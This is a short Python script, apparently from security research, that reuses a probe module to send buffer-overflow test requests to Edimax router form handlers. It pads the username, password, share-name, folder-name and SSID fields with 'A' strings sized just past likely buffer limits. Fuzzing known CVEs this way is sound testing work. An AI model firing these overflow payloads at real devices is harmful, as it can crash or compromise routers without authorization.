import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-usb-probe3.json'
cases = []
for n in (144, 152, 156, 159):
    cases.append({'name':f'formUSBAccount_addFolder_UserName_{n}','path':'/goform/formUSBAccount','body':f'addFolder=1&Share=ON&Required=ON&UserName={"A"*n}&Password=pw&USBReadWrite=1','markers':[]})
for n in (112, 120, 124, 127):
    cases.append({'name':f'formUSBAccount_addFolder_Password_{n}','path':'/goform/formUSBAccount','body':f'addFolder=1&Share=ON&Required=ON&UserName=user1&Password={"A"*n}&USBReadWrite=1','markers':[]})
for n in (288, 320, 352, 383):
    cases.append({'name':f'formUSBFolder_addFolder_ShareName_{n}','path':'/goform/formUSBFolder','body':f'addFolder=1&AllF=ON&ShareName={"A"*n}&SelectName=share&configNum=0','markers':[]})
for n in (288, 320, 384, 448):
    cases.append({'name':f'formUSBFolder_addFolder_SelectName_{n}','path':'/goform/formUSBFolder','body':f'addFolder=1&AllF=ON&ShareName=share1&SelectName={"A"*n}&configNum=0','markers':[]})
for rep in (1,2,3):
    cases.append({'name':f'formUSBFolder_addFolder_ShareName_512_repeat{rep}','path':'/goform/formUSBFolder','body':f'addFolder=1&AllF=ON&ShareName={"A"*512}&SelectName=share&configNum=0','markers':[]})
for rep in (1,2,3):
    cases.append({'name':f'formUSBFolder_addFolder_SelectName_512_repeat{rep}','path':'/goform/formUSBFolder','body':f'addFolder=1&AllF=ON&ShareName=share1&SelectName={"A"*512}&configNum=0','markers':[]})
for n in (1025, 1050, 1080, 1100):
    cases.append({'name':f'formiNICSiteSurvey_done_selSSID_{n}','path':'/goform/formiNICSiteSurvey','body':f'done=1&selSSID={"A"*n}&selChan=1','markers':[]})
p.CASES = cases
p.main()
